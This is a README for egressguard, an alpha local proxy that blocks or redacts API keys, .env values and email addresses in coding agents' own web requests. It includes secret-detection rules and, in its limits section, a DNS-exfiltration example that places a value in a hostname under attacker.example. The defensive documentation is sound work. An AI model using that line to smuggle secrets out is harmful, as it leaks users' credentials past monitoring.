<h1 align="center">egressguard</h1>

<p align="center">
  <strong>Keep your coding agent from leaking secrets and your identity through its own web requests.</strong>
</p>

<p align="center">
  <a href="https://github.com/ftaakash/agent-egress-dlp/actions/workflows/ci.yml"><img alt="CI" src="https://github.com/ftaakash/agent-egress-dlp/actions/workflows/ci.yml/badge.svg"></a>
  <a href="https://github.com/ftaakash/agent-egress-dlp/actions/workflows/codeql.yml"><img alt="CodeQL" src="https://github.com/ftaakash/agent-egress-dlp/actions/workflows/codeql.yml/badge.svg"></a>
  <a href="https://pypi.org/project/agent-egress-dlp/"><img alt="PyPI" src="https://img.shields.io/pypi/v/agent-egress-dlp"></a>
  <a href="https://github.com/ftaakash/agent-egress-dlp/releases"><img alt="Release" src="https://img.shields.io/github/v/release/ftaakash/agent-egress-dlp"></a>
  <img alt="Python 3.12+" src="https://img.shields.io/badge/python-3.12%2B-blue">
  <img alt="Windows | Linux" src="https://img.shields.io/badge/platform-windows%20%7C%20linux-lightgrey">
  <a href="LICENSE"><img alt="Licence: MIT" src="https://img.shields.io/badge/licence-MIT-blue"></a>
</p>

<p align="center">
  <a href="#install">Install</a> ·
  <a href="#try-it-in-one-minute">Demo</a> ·
  <a href="#use-it">Usage</a> ·
  <a href="#the-package">Package</a> ·
  <a href="#how-it-works">How it works</a> ·
  <a href="#policy">Policy</a> ·
  <a href="#how-it-is-security-tested">Security testing</a> ·
  <a href="#what-it-does-not-do">Limits</a>
</p>

Coding agents such as Claude Code and Codex fetch web pages, run `curl` and call MCP servers on their own.
Model-side redaction only sees the prompt, so it misses that traffic. **egressguard** is a local proxy for it:
it blocks or redacts API keys, `.env` values, email addresses and your own identity before they leave your
machine, and passes the model API through **without decrypting it**.

```console
$ egressguard run -- claude
```

> [!NOTE]
> **Under testing.** v0.4.1 is an early (alpha) release. It is tested in CI on Windows and Linux and
> [end to end with Claude Code](#tested-with-a-real-agent) on Windows, but not yet with Codex, MCP servers or
> on macOS, and its options may still change between versions. Try it on non-critical work first, and please
> [tell me what happened](#feedback-wanted).

## New in 0.4.x

**0.4.1:** on PyPI as **`agent-egress-dlp`** (`pip install agent-egress-dlp`). PyPI refused the name
`egressguard` as too similar to an existing project. The command and the import name are still `egressguard`, and
the code is the same as 0.4.0.

**0.4.0:**

> [!IMPORTANT]
> **If you run 0.3.1 or earlier, upgrade.** This release fixes two flaws from a security scan and four bypasses.

- **Security fixes.** A program planted in a cloned repository could run, and allowed values could reach the
  log in clear. The new [bypass suite](docs/security/bypass-tests.md) also found four bypasses, including a way
  to get an uninspected tunnel by claiming a model API's name. Details are in
  [docs/security](docs/security/README.md).
- **Session digest.** `egressguard report --last` shows what left the machine, per host and per rule, as text or
  Markdown.
- **Security checks in CI.** A dependency audit, Bandit and CodeQL run on every push.

Full history: [CHANGELOG.md](CHANGELOG.md).

## The problem

The agent also makes its own requests, and those carry data too:

- Claude Code put the user's email address in the `User-Agent` of its web requests
  ([anthropics/claude-code#107757](https://github.com/anthropics/claude-code/issues/107757)).
- Codex users ask for a local pre-submit DLP layer for secrets
  ([openai/codex#25585](https://github.com/openai/codex/issues/25585)).
- Teams worry about what their agents send without being asked
  ([HN: "OpenAI seems to be silently re-enabling model training on Codex chats"](https://news.ycombinator.com/item?id=50352757)).

## Install

You need Python 3.12 or newer, on Windows or Linux. Installing changes nothing on your system: no system proxy,
no trust-store change, no persistent environment variables.

**From PyPI** (recommended), into a virtual environment:

```console
py -m venv .venv
.venv\Scripts\python -m pip install agent-egress-dlp
.venv\Scripts\egressguard --version
```

On Linux, use `python3 -m venv .venv`, `.venv/bin/python -m pip install agent-egress-dlp` and
`.venv/bin/egressguard --version`. The package is called `agent-egress-dlp`; the command it installs is
`egressguard`.

**From the release wheel**, the same file as on PyPI, attached to the
[v0.4.1 release](https://github.com/ftaakash/agent-egress-dlp/releases/tag/v0.4.1):

```console
.venv\Scripts\python -m pip install https://github.com/ftaakash/agent-egress-dlp/releases/download/v0.4.1/agent_egress_dlp-0.4.1-py3-none-any.whl
```

**From source:**

```console
git clone https://github.com/ftaakash/agent-egress-dlp
cd agent-egress-dlp
py -m venv .venv
.venv\Scripts\python -m pip install .
```

## Try it in one minute

The demo needs no account, no API key and no network. It starts two local HTTPS servers with a throwaway CA:
`tools.example.test` plays a third-party site and `api.model.test` plays the model API. It then runs a
stand-in agent through `egressguard run` with Python, curl and Node, and shows what the servers received.

```console
egressguard demo
```

<details>
<summary><strong>Real output from Windows 11</strong> (abridged; full run in <a href="docs/demo.txt">docs/demo.txt</a>)</summary>

```text
== 1. What the agent saw (egressguard run -- python -m egressguard.demo_agent all)
  [python] POST tools  body has an AWS key                       -> 403 egressguard: blocked request to tools.example.test: aws_access_key in body
  [python] GET  tools  email in User-Agent                       -> 200 {"ok": true, "server": "tools.example.test"}
  [python] GET  tools  $DEMO_API_TOKEN in URL                    -> 403 egressguard: blocked request to tools.example.test: registered_secret in url
  [python] POST model  prompt (trusts ONLY the real server's CA) -> 200 {"ok": true, "server": "api.model.test"}
  [curl]   POST tools  body has an AWS key                       -> 403 egressguard: blocked request to tools.example.test: aws_access_key in body
  [curl]   GET  tools  email in User-Agent                       -> 200 {"ok": true, "server": "tools.example.test"}
  [curl]   POST model  prompt (trusts ONLY the real server's CA) -> 200 {"ok": true, "server": "api.model.test"}
  [node]   POST tools  body has an AWS key                       -> 403 egressguard: blocked request to tools.example.test: aws_access_key in body
  [node]   GET  tools  email in User-Agent                       -> 200 {"ok": true, "server": "tools.example.test"}

== 2. What the servers actually received
  tools.example.test   GET  /fetch?q=docs            User-Agent: demo-agent/1.0 ([REDACTED:email])
  api.model.test       POST /v1/messages             body: {"prompt": "my key is AKIAIOSFODNN7EXAMPLE, mail dev.user@example.com"
  ...
  -> 3 requests reached tools.example.test, none with the AWS key or the token; 2 reached api.model.test unchanged.
```

</details>

The model-host lines prove the passthrough. Those clients trust only the fake server's own CA, so a `200` means
egressguard did not present its own certificate and did not decrypt the connection. All values are fake: the
AWS documentation example key and an `example.com` address.

## Use it

```console
egressguard run -- claude                                   # or codex, or any command
egressguard report --last                                   # what left the machine in that session
egressguard report --last --format markdown > session.md    # for a pull request or audit evidence
```

While the agent runs, your terminal gets one line per event. The value itself is never printed.

```text
egressguard: blocked aws_access_key in body (tools.example.test)
egressguard: redacted email in header:User-Agent (tools.example.test)
```

When something is blocked, the agent gets a `403` that names the rule. When something is redacted, the response
carries an `X-Egressguard: redacted; rules=email` header.

| Command | What it does |
|---|---|
| `egressguard run [options] -- <command>` | runs the command behind the proxy, then stops the proxy and deletes the session files |
| `egressguard report [--last \| --session ID] [--format text\|markdown] [--log FILE]` | lists sessions, or prints one session's digest |
| `egressguard demo` | the offline demo above |
| `egressguard --version` | prints the installed version |

Options for `run`:

| Option | Effect |
|---|---|
| `--policy FILE` | use this policy file (see [Policy](#policy)) |
| `--log FILE` | event log (default `~/.egressguard/egress.jsonl`) |
| `--quiet` | no live line for each block or redaction; the summary still prints |
| `--extra-ca PEM` | an extra CA to trust upstream and in the agent, such as a corporate CA; repeatable |
| `--resolve HOST=IP:PORT` | connect to HOST at IP:PORT instead, like `curl --resolve`, for local test servers; repeatable |

## What it catches

| Rule | Matches | Default |
|---|---|---|
| `private_key`, `aws_access_key`, `github_token`, `anthropic_key`, `openai_key`, `stripe_key` | known key formats | **block** |
| `registered_secret` | exact values from `.env` and from environment variables named like `*_TOKEN`, `*_SECRET`, `*_API_KEY`, `*_PASSWORD` (also URL-encoded) | **block** |
| `git_email` | your `git config user.email` | redact |
| `email` | any email address | redact |
| `os_username` | your OS account name (skipped for generic names such as `admin` or `runner`) | redact |

egressguard checks the URL, every header and the body of each non-model request, plus outbound WebSocket
messages. If inspection itself fails, the request is blocked.

## The package

| | |
|---|---|
| **Package name** | `agent-egress-dlp` on [PyPI](https://pypi.org/project/agent-egress-dlp/) (import name and command: `egressguard`) |
| **Version** | 0.4.1 (alpha, `Development Status :: 3 - Alpha`) |
| **Python** | 3.12 or newer (`requires-python = ">=3.12"`); tested on 3.12 and 3.14 |
| **Platforms** | Windows and Linux (tested); macOS not yet tested |
| **Licence** | MIT (SPDX `MIT`, `LICENSE` included in the wheel) |
| **Command** | `egressguard` (entry point `egressguard.cli:main`) |
| **Dependencies** | `mitmproxy>=12.3,<13`, `cryptography>=42`, `certifi`, `ruamel.yaml>=0.18` |
| **Extras** | `dev`: `pytest>=8`, `ruff>=0.6`, `mypy>=1.11` |
| **Typed** | yes: ships `py.typed`, checked with `mypy --strict` |
| **Files** | pure-Python wheel `agent_egress_dlp-0.4.1-py3-none-any.whl` (about 40 KB) and sdist `agent_egress_dlp-0.4.1.tar.gz` (about 60 KB) |
| **Install footprint** | about 42 packages and 83 MB on Windows, almost all from mitmproxy |
| **PyPI page** | [PYPI.md](PYPI.md) (the package's long description) |
| **PyPI status** | published; checked with `twine check --strict` before upload |

The same wheel and sdist are attached to the [v0.4.1 release](https://github.com/ftaakash/agent-egress-dlp/releases/tag/v0.4.1)
with a `SHA256SUMS` file. Check a download against it before installing; PyPI shows the same SHA-256
values under each file's "view hashes" link.

Keywords: `dlp`, `proxy`, `coding-agents`, `secrets`, `mitmproxy`, `security`, `claude-code`, `codex`, `mcp`.
Classifiers also list `Environment :: Console`, `Intended Audience :: Developers`,
`Topic :: Internet :: Proxy Servers` and `Topic :: Security`.

## Tested with a real agent

Claude Code 2.1.330, signed in with a claude.ai account, on Windows 11, on 2026-11-26 and 2026-11-27. The agent
was allowed to run only `curl` and was asked to send fake values to a local fake server. No user settings, hooks
or MCP servers were loaded. To reproduce it, run `python scripts/claude_code_e2e.py --claude <path to claude>`.
Full output of the latest run: [docs/real-agent-claude-code.txt](docs/real-agent-claude-code.txt).

| The agent ran `curl` with | egressguard | The server received |
|---|---|---|
| the AWS example key in the body | blocked: 403 naming `aws_access_key` | nothing |
| a fake email in `User-Agent` | redacted | `agent-test/1.0 ([REDACTED:email])` |
| a token from the project's `.env` in the URL | blocked: 403 naming `registered_secret` | nothing |
| the same email, with `curl -i` | redacted; the response carried `X-Egressguard: redacted; rules=email` | `agent-test/1.0 ([REDACTED:email])` |

Meanwhile, Claude Code's own model connections to `api.anthropic.com` (7 per run) passed through without
decryption. Its telemetry requests to Datadog were decrypted, checked (nothing found) and forwarded. So Claude
Code used the proxy and trusted the per-session CA without any change to the system.

<details>
<summary>What the first runs taught</summary>

In the first runs, redaction was invisible: the agent read the plain 200 and reported the email as "not
flagged". Since then, every redacted request's response carries the `X-Egressguard` header. With `curl -i`, the
agent read it and reported the redaction correctly. Without `-i`, it now says it cannot tell, which is true. In
the terminal, `egressguard run` printed a line for each block and redaction as it happened.

</details>

## How it works

```text
 agent process tree                      egressguard
 ┌───────────────┐  HTTPS_PROXY  ┌───────────────────────────────┐        ┌───────────────────┐
 │ claude / curl │──────────────▶│ mitmproxy + egressguard addon │──TLS──▶│ third-party hosts │
 │ node / python │               │ 127.0.0.1:<free port>         │        └───────────────────┘
 └───────────────┘               │ model hosts: tunnelled as-is  │──TCP tunnel, not decrypted──▶ model API
                                 └───────────────┬───────────────┘
                                                 ▼
                                 ~/.egressguard/egress.jsonl (values stored as keyed hashes)
```

`egressguard run` starts the proxy on a free local port. It runs your command with proxy and CA settings in
**that process's environment only**:

- `HTTPS_PROXY` / `HTTP_PROXY`;
- a CA bundle with the proxy CA **plus** the public roots in `SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE` and
  `CURL_CA_BUNDLE` (these variables replace the trust store, so the public roots must be in the bundle);
- `NODE_EXTRA_CA_CERTS` and `NODE_USE_ENV_PROXY=1` (Node 24 fetch ignores `HTTPS_PROXY` without it);
- a per-session curl config through `CURL_HOME` (Windows' Schannel curl ignores `CURL_CA_BUNDLE`);
- per-process git settings (`GIT_CONFIG_COUNT`), which also cover Git for Windows with Schannel.

It changes no system proxy, trust store, firewall rule or persistent environment variable. When the command
exits, the proxy is stopped and the session files are deleted. The proxy CA lives in `~/.egressguard/ca/` (or
`$EGRESSGUARD_HOME`), and only processes started through `egressguard run` trust it.

**Nothing runs from the project folder.** The project folder may be a repository you just cloned, so egressguard
never runs anything from it. The programs it starts (your agent, `git`, `taskkill`) are found on absolute
`PATH` entries only. The proxy process starts from its own session folder with Python's `-P`, so a planted
`egressguard/` or `mitmproxy/` package is never imported.

**Passthrough is decided by address.** Model API hosts are passed through as an encrypted tunnel. The decision
uses the address the client actually connects to, never the server name it claims in TLS (SNI) or a `Host`
header. Naming a model host does not buy an uninspected tunnel elsewhere.

**What each action does:**

- **Block** answers with a 403 whose text names the rule, so the agent can see why and recover. A blocked request
  never opens a connection to the destination (`connection_strategy=lazy`).
- **Redact** replaces the value with `[REDACTED:<rule>]`.
- **Log** lets the value through and records it.

**It fails closed.** A request is blocked if:

- inspection itself fails;
- the body uses a `Content-Encoding` egressguard cannot decode (unknown, or stacked like `gzip, gzip`);
- a value that should be redacted sits in a body that is not plain text.

The body's raw bytes are scanned as well as its decoded text, so a misleading charset or byte-order mark cannot
hide a value. Hosts for the allowlist and the passthrough list come from the connection target, never from the
`Host` header.

Outbound WebSocket messages are checked too: block drops the message and redact rewrites it. Other non-HTTP data
inside an intercepted connection is also checked, and any block or redact finding closes the connection.

**What the agent and you see.** Responses to blocked and redacted requests carry an `X-Egressguard` header, for
example `blocked; rules=aws_access_key` or `redacted; rules=email`. The header goes to the agent only, never
upstream. The agent notices it when its tool shows headers (`curl -i`, most HTTP libraries); plain `curl` does
not print them. In your terminal, `egressguard run` prints a line for every block and redaction as it happens,
never with the value itself. `--quiet` turns those lines off; the end-of-session summary always prints.

## Policy

Policies are optional. They use one format and can come from three places:

| Where | Trusted? | What it can do |
|---|---|---|
| `--policy FILE` | yes | anything; when you pass it, a `.egressguard.yml` in the project is not read |
| `~/.egressguard/config.yml` (your own config) | yes | anything |
| `.egressguard.yml` in the directory you run from | no: it can arrive with a cloned repository | only tighten: stricter actions, removing passthrough hosts, extra `.env` files inside the project |

Without the first two, the built-in defaults are the trusted base. A repository's file cannot:

- set a rule to a weaker action;
- add allowlist entries or passthrough hosts;
- read `.env` files outside the project;
- turn off `secrets.environment`.

`egressguard run` names each ignored setting when it starts. The format:

```yaml
rules:                     # change any rule's action: block, redact or log
  email: log
passthrough_hosts:         # model APIs: tunnelled, never decrypted (this list replaces the default)
  - api.anthropic.com
  - api.openai.com
  - generativelanguage.googleapis.com
allow:                     # hosts that may receive values of given rules
  - host: api.mycompany.com
    rules: [registered_secret]
secrets:
  env_files: [.env]        # files whose values are registered secrets
  environment: true        # also register secret-looking environment variables
```

An unknown key, rule or action in any of the files stops `egressguard run` with exit code 2 before anything
starts. When your trusted policy is looser than the defaults, `egressguard run` says how when it starts.

## Log and report

Events go to `~/.egressguard/egress.jsonl` (or `--log`). A matched value is stored only as an HMAC-SHA256 prefix
with a random per-install key, never in clear. Paths are logged without the query string.

After a session, `egressguard report --last` prints a digest you can read in a minute:

- what left the machine per host (forwarded, redacted, blocked, methods, paths);
- what was blocked or redacted per rule, and where;
- which model hosts were passed through.

Findings inside a blocked request show as `dropped`, since nothing of that request was sent.

```console
egressguard report                      # list of sessions, newest first, then totals
egressguard report --last               # digest of the most recent session
egressguard report --session 0304c29e   # digest of one session
egressguard report --last --format markdown > session.md   # for a pull request, an issue or audit evidence
```

<details>
<summary>Digest from the demo</summary>

```text
What left the machine
  Host                                      Forwarded  Redacted  Blocked (not sent)  Methods       Paths
  tools.example.test                                0         3                   4  POST, GET     /upload, /fetch, /search

Blocked and redacted, by rule
  Rule                  Action    Where                     Hosts                           Count
  email                 dropped   header:User-Agent         tools.example.test                  4
  aws_access_key        block     body                      tools.example.test                  3
  email                 redact    header:User-Agent         tools.example.test                  3
  registered_secret     block     url                       tools.example.test                  1
```

The report holds no matched values. The `.env` token blocked in the demo was in a query string, which is never
logged.

</details>

## How it is security-tested

| Check | What it covers |
|---|---|
| **Bypass suite** ([table](docs/security/bypass-tests.md)) | 36 tests that try to get a fake secret past egressguard: encodings, compressed and chunked bodies, byte-order marks, look-alike hosts, a fake TLS server name, a stopped proxy, inputs built to make the regexes slow. It found four bypasses, fixed in 0.4.0. Five techniques it still misses are kept as tests that must keep failing. |
| **Security scan** of v0.3.1 ([report and fixes](docs/security/README.md)) | The request-handling code. Both findings are fixed in 0.4.0. |
| **CI on every push** | 129 tests on Ubuntu and Windows with Python 3.12 and 3.14; a dependency audit (pip-audit); Bandit (medium severity and above); CodeQL (security-extended). One accepted exception, with reasons: tornado's advisories, which mitmproxy pins and egressguard never imports. |
| **Reporting a vulnerability** | Privately, through GitHub's private vulnerability reporting. See [SECURITY.md](SECURITY.md). |

## What it does not do

- **It is not enforcement.** Anything that ignores `HTTPS_PROXY` goes around it:
  - On Windows, PowerShell 5.1 `Invoke-WebRequest` ignores `HTTPS_PROXY` (it went direct in testing).
  - `curl -q` skips the curl config.
  - Node before 24, or libraries that build their own HTTP agent, may ignore the proxy variables.
  - Clients that pin certificates fail rather than leak.
  - DNS lookups, git over SSH and other non-HTTP protocols never pass through the proxy, so a value in a
    hostname (`nslookup <value>.attacker.example`) is not seen.
- **It does not scan model traffic.** A secret in a prompt reaches the model provider as before.
- `NO_PROXY` is removed for the agent, so local services the agent calls over HTTP also go through the proxy.
- The per-session curl config replaces your own `~/.curlrc` for that session. It also sets Schannel's
  revocation check to best effort, because the proxy CA has no revocation endpoint.
- **Detection is regex and exact match only.** It misses encoded or split secrets, and unregistered secrets that
  do not look like a known format. Every technique tested so far, caught or not, is listed in
  [docs/security/bypass-tests.md](docs/security/bypass-tests.md).

**Tested so far:**

- CI on Ubuntu and Windows (see above).
- Locally on Windows 11 with Python 3.14, Schannel curl 8.18 and 8.22, Node 24 and Git for Windows 2.53
  (Schannel).
- Claude Code 2.1.330 end to end on Windows 11.

**Not yet tested:**

- Codex and other agents.
- Claude Code on Linux or macOS.
- MCP servers, HTTP/2 and streaming.
- Real WebSocket traffic (the WebSocket and raw-TCP checks have unit tests only).
- macOS.

## Dependencies and licences

egressguard is MIT licensed and contains no third-party code. Its direct dependencies:

| Dependency | Licence |
|---|---|
| `mitmproxy` | MIT |
| `cryptography` | Apache-2.0 OR BSD-3-Clause |
| `certifi` | MPL-2.0 |
| `ruamel.yaml` | MIT |

mitmproxy is heavy: a clean install pulls in 42 packages (83 MB on Windows). All of them are reviewed in
[docs/licences.md](docs/licences.md). In short:

- All are permissive (MIT, BSD, Apache-2.0, PSF), with these exceptions:
  - four LGPL packages: `ldap3`, `urwid`, and on Windows `mitmproxy-windows` (bundles the WinDivert driver) and
    `pydivert`;
  - MPL-2.0 files in `certifi` and `publicsuffix2`.
  - None is GPL-only.
- `mitmproxy_rs` and `mitmproxy-linux` declare no licence in their wheels, but they are MIT upstream.
- Installing egressguard from source or as a wheel uses these as separate, unmodified libraries, which fits MIT.
  A single bundled executable would need more care (see the review). This is not legal advice.

## How it differs from nearby tools

| Tool | What its own README says | Difference |
|---|---|---|
| [Ficta](https://github.com/SerovaAI/ficta) | redaction proxy for model traffic; does not catch what the agent sends itself via `curl`, MCP tools or other non-model traffic | that non-model traffic is egressguard's whole scope |
| [Veil (PAIArtCom)](https://github.com/PAIArtCom/Veil) | masks secrets and PII before provider egress and restores them locally; remote MCP egress classification listed as not yet supported | egressguard leaves model traffic alone and inspects the agent's own requests |
| [veil (lemonadesaltbagel)](https://github.com/lemonadesaltbagel/veil) | replaces names, emails and secrets with pseudonyms in what the model sees, and swaps them back locally | model-side and reversible; egressguard works on outbound tool traffic |
| [ExfilGuard](https://github.com/laurikari/exfilguard) | egress proxy with TLS inspection and destination/method rules; forwards bodies without interpreting their content | egressguard decides by content, not destination |

## Roadmap

See [docs/later.md](docs/later.md). Next up:

- tests with Codex and with real MCP servers over HTTP;
- a CRL endpoint for the proxy CA, and merging your own curl config instead of replacing it;
- macOS.

## Feedback wanted

The most useful report right now: you ran `egressguard run -- <your agent>` and it caught something, missed
something or broke something. Please [open an issue](https://github.com/ftaakash/agent-egress-dlp/issues/new)
with:

- the agent and its version;
- your OS;
- what you expected;
- the output of `egressguard report --last`.

The report holds no matched values. It has only rule names, counts, host names and the log file's path. Remove
the path and any host names you would rather not share.

## Development

See [CONTRIBUTING.md](CONTRIBUTING.md). For security issues, see [SECURITY.md](SECURITY.md).

---

<p align="center">
  MIT licensed · built on <a href="https://mitmproxy.org/">mitmproxy</a> ·
  <a href="CHANGELOG.md">Changelog</a> ·
  <a href="docs/licences.md">Dependency licences</a> ·
  <a href="SECURITY.md">Security policy</a> ·
  <a href="https://github.com/ftaakash/agent-egress-dlp/issues">Issues</a>
</p>
